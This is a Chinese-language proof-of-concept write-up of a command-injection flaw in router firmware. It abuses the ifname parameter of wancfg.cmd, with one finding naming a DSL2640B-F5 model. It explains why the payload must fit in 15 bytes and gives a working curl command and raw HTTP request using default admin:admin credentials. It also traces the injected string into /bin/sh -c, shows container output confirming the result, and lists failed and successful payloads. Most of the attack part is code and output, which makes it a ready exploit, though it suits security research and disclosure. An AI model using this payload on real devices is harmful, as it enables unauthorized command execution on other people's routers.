1. **末字节清零**：`ifname` 的最后一个字符被 `sb $zero, 0x107($v1)`（0x488df0）置 0；
2. **源/目标重叠**：`ifname` 缓冲 `$sp+0x128`，sprintf 目标 `$sp+0x138` —— 仅隔 16 字节。
 sprintf 先写目标再逐字读取源串，导致源串尾部被输出覆盖 ⇒ **payload 必须 ≤15 字节**。

因此 payload 采用 `;mkdir /var/wc1;#`（15 字节，`#` 同时吸收"末字节清零"并注释掉模板尾部的 `/wanup`）。

```bash
curl -s -u admin:admin --get --data-urlencode 'ifname=;mkdir /var/wc1;#' \
 http://127.0.0.1:<port>/wancfg.cmd
```

等价原始报文：

```http
GET /wancfg.cmd?ifname=%3Bmkdir%20/var/wc1%3B%23 HTTP/1.1
Host: 192.168.1.1
Authorization: Basic YWRtaW46YWRtaW4=
Connection: close
```

设备执行（sprintf @0x488dfc → `bcmSystemEx` @0x488e10 → `fork`+`execve("/bin/sh",{"sh","-c",…})`）：

```sh
echo 3 > /proc/var/fyi/wan/;mkdir /var/wc1;#/wanup
```

```
req=200
docker exec <container> /x86/busybox ls -ld /var/wc1
drwxr-xr-x 2 admin root 4096 Oct 17 08:22 /var/wc1 ✅
```

| payload | 结果 |
|---|---|
| `eth0;echo PWNED_WANCFG>/var/pwn1` | 容器 stderr 出现 `/proc/var/fyi/wan/eth0: cannot create`（第一段执行）→ 但后续被 sprintf 自身覆盖，marker 未落地 |
| `eth0;mkdir /var/pwndir;X` | `mkdir: Cannot create directory '/v/wanup'` —— 命令被截断成 `…;mkdir /v` + 模板尾串 |
| `;mkdir /var/wc1;#`（15B） | **成功** |

DSL2640B-F5（`portmapcfg.cmd`）已用落地文件多次实锤；本条目在同一容器内独立复现，
两者共同证明"Web 参数 → `/bin/sh -c`"在本固件中普遍成立。
